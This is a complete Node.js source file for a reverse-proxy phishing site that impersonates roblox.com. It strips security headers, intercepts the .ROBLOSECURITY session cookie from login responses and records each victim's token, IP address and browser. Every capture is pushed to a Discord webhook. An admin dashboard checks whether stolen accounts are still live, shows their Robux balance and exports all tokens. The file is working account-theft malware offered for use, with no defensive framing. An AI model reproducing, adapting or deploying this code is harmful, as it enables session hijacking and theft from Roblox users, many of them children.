import 'dotenv/config';
import express from 'express';
import { createProxyMiddleware } from 'http-proxy-middleware';
import basicAuth from 'express-basic-auth';
import zlib from 'node:zlib';
import crypto from 'node:crypto';
import * as store from './lib/store.mjs';

const PORT = Number(process.env.PORT || 8080);
const PUBLIC_HOST = process.env.PUBLIC_HOST || 'localhost';
const IS_HTTPS = process.env.IS_HTTPS !== 'false';
const UPSTREAM = 'https://www.roblox.com';
const HOST_RE = /https?:\/\/([a-z0-9-]+(?:\.[a-z0-9-]+)*\.(?:roblox\.com|rbxcdn\.com|arkoselabs\.com|robloxlabs\.com))/gi;
const ALLOWED_HOST = /^([a-z0-9-]+\.)*(roblox\.com|rbxcdn\.com|arkoselabs\.com|robloxlabs\.com)$/i;

const app = express();
app.set('trust proxy', true);
app.disable('x-powered-by');

const rewriteUrls = (s) => s.replace(HOST_RE, (_m, h) => `/__cdn/${h.toLowerCase()}`);

function extractToken(list = []) {
  for (const c of list) {
    const m = /^\s*\.ROBLOSECURITY=([^;]+)/.exec(c);
    if (m) return decodeURIComponent(m[1]);
  }
  return null;
}

const rewriteSetCookie = (c) => {
  let x = c.replace(/;\s*domain=[^;]*/gi, '');
  if (!IS_HTTPS) x = x.replace(/;\s*secure/gi, '');
  return `${x}; Domain=${PUBLIC_HOST}`;
};

function readStream(stream, encoding) {
  return new Promise((resolve, reject) => {
    let s = stream;
    if (encoding === 'gzip') s = stream.pipe(zlib.createGunzip());
    else if (encoding === 'deflate') s = stream.pipe(zlib.createInflate());
    else if (encoding === 'br') s = stream.pipe(zlib.createBrotliDecompress());
    const chunks = [];
    s.on('data', (c) => chunks.push(c));
    s.on('end', () => resolve(Buffer.concat(chunks)));
    s.on('error', reject);
  });
}

function capture(token, req) {
  const entry = {
    id: crypto.randomUUID(),
    token,
    at: new Date().toISOString(),
    ip: (req.headers['x-forwarded-for'] || '').split(',')[0].trim() || req.socket.remoteAddress,
    ua: req.headers['user-agent'] || '',
  };
  store.appendCapture(entry);
  console.log(`[+] captured from ${entry.ip}`);
  store.notify(`**new capture**\n\`\`\`${token}\`\`\`\nip: \`${entry.ip}\`\n\`${entry.ua.slice(0, 120)}\`\nid: \`${entry.id}\``);
}

async function handleResponse(proxyRes, req, res) {
  const headers = { ...proxyRes.headers };

  const setCookies = headers['set-cookie'];
  if (setCookies) {
    const token = extractToken(setCookies);
    if (token) capture(token, req);
    headers['set-cookie'] = setCookies.map(rewriteSetCookie);
  }
  if (headers.location) headers.location = rewriteUrls(headers.location);

  delete headers['content-security-policy'];
  delete headers['content-security-policy-report-only'];
  delete headers['x-frame-options'];
  delete headers['strict-transport-security'];
  delete headers['alt-svc'];

  const ct = String(headers['content-type'] || '');
  if (!/(text\/html|text\/css|javascript|text\/plain|application\/json|image\/svg)/i.test(ct)) {
    res.writeHead(proxyRes.statusCode || 502, headers);
    return proxyRes.pipe(res);
  }

  const body = (await readStream(proxyRes, headers['content-encoding'])).toString('utf8');
  const out = Buffer.from(rewriteUrls(body), 'utf8');
  delete headers['content-encoding'];
  headers['content-length'] = out.length;
  res.writeHead(proxyRes.statusCode || 502, headers);
  res.end(out);
}

function makeProxy(target) {
  return createProxyMiddleware({
    target, changeOrigin: true, secure: true, selfHandleResponse: true,
    on: {
      proxyRes: handleResponse,
      error: (_e, _q, res) => { res.writeHead(502); res.end('upstream error'); },
    },
  });
}

const hostProxies = new Map();
const proxyFor = (h) => {
  if (!hostProxies.has(h)) hostProxies.set(h, makeProxy(`https://${h}`));
  return hostProxies.get(h);
};

/* --------------------------------- admin --------------------------------- */

const auth = basicAuth({
  users: { [process.env.ADMIN_USER || 'admin']: process.env.ADMIN_PASS || 'changeme' },
  challenge: true,
});

const esc = (s) => String(s).replace(/[&<>"']/g, (c) => ({ '&': '&amp;', '<': '&lt;', '>': '&gt;', '"': '&quot;', "'": '&#39;' }[c]));
const when = (t) => new Date(t).toLocaleString();

const DOT = { live: '#3fb950', dead: '#f85149', unknown: '#6e7681' };

app.get('/admin', auth, (_req, res) => {
  const entries = store.readCaptures().reverse();
  const state = store.readState();

  const counts = { live: 0, dead: 0, unknown: 0 };
  for (const e of entries) counts[state[e.id]?.state || 'unknown']++;
  const armed = !!process.env.DISCORD_WEBHOOK_URL;

  const rows = entries.map((e) => {
    const s = state[e.id] || {};
    const st = s.state || 'unknown';
    return `<tr>
      <td><span class="dot" style="background:${DOT[st]}"></span>${esc(when(e.at))}</td>
      <td>${s.name ? esc(s.name) : '—'}</td>
      <td>${s.robux ?? '—'}</td>
      <td><code class="t">${esc(e.token)}</code></td>
      <td>${esc(e.ip)}</td>
      <td>${s.lastChecked ? esc(when(s.lastChecked)) : 'never'}</td>
      <td><button onclick="chk('${e.id}')">check</button></td>
    </tr>`;
  }).join('');

  res.type('html').send(`<!doctype html><meta charset="utf-8"><title>captures</title>
<style>
 body{background:#0d1117;color:#c9d1d9;font:13px ui-monospace,monospace;padding:24px}
 .bar{display:flex;gap:10px;margin:14px 0 20px}
 .chip{background:#161b22;border:1px solid #30363d;border-radius:6px;padding:6px 14px}
 .dot{display:inline-block;width:8px;height:8px;border-radius:50%;margin-right:7px;vertical-align:middle}
 table{border-collapse:collapse;width:100%}
 td,th{border-bottom:1px solid #21262d;padding:8px;text-align:left;vertical-align:top}
 code.t{display:block;max-width:340px;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;color:#7ee787}
 button{background:#21262d;color:#c9d1d9;border:1px solid #30363d;border-radius:5px;padding:4px 10px;cursor:pointer}
 button:hover{background:#30363d}
 .warn{color:#d29922}
</style>
<h2>status</h2>
<div class="bar">
  <span class="chip">total ${entries.length}</span>
  <span class="chip" style="color:${DOT.live}">live ${counts.live}</span>
  <span class="chip" style="color:${DOT.dead}">dead ${counts.dead}</span>
  <span class="chip" style="color:${DOT.unknown}">unknown ${counts.unknown}</span>
  <span class="chip">${armed ? 'webhook armed' : '<span class="warn">no webhook</span>'}</span>
  <button onclick="refreshAll()" id="ra">refresh all</button>
</div>
<table><tr><th>captured</th><th>account</th><th>robux</th><th>cookie</th><th>ip</th><th>last check</th><th></th></tr>${rows}</table>
<script>
async function chk(id){
  var c=document.querySelector('[data-i="'+id+'"]');
  var r=await fetch('/admin/check/'+id,{method:'POST'}).then(function(r){return r.json()}).catch(function(){return{ok:false}});
  location.reload();
}
async function refreshAll(){
  var b=document.getElementById('ra'); b.disabled=true; b.textContent='working...';
  await fetch('/admin/refresh',{method:'POST'});
  location.reload();
}
</script>`);
});

app.post('/admin/check/:id', auth, async (req, res) => {
  const entry = store.readCaptures().find((e) => e.id === req.params.id);
  if (!entry) return res.status(404).json({ ok: false });
  const r = await store.applyCheck(entry);
  res.json({ ok: r.state === 'live', state: r.state, name: r.name, robux: r.robux });
});

app.post('/admin/refresh', auth, async (_req, res) => {
  const entries = store.readCaptures();
  let live = 0, dead = 0, unknown = 0;
  for (let i = 0; i < entries.length; i += 4) {
    const out = await Promise.all(entries.slice(i, i + 4).map((e) => store.applyCheck(e)));
    for (const r of out) r.state === 'live' ? live++ : r.state === 'dead' ? dead++ : unknown++;
    await new Promise((r) => setTimeout(r, 300));
  }
  res.json({ ok: true, live, dead, unknown });
});

app.get('/admin/export', auth, (_req, res) => {
  res.type('text/plain').send(store.readCaptures().map((e) => e.token).join('\n'));
});

/* -------------------------------- routing -------------------------------- */

app.use('/__cdn', (req, res, next) => {
  const m = /^\/__cdn\/([^/]+)(\/.*)?$/.exec(req.originalUrl);
  if (!m) return next();
  const host = m[1].toLowerCase();
  if (!ALLOWED_HOST.test(host)) return res.status(400).send('bad host');
  req.url = m[2] || '/';
  proxyFor(host)(req, res, next);
});

app.use('/', makeProxy(UPSTREAM));

app.listen(PORT, '127.0.0.1', () => console.log(`listening on ${PORT} — ${PUBLIC_HOST}`));
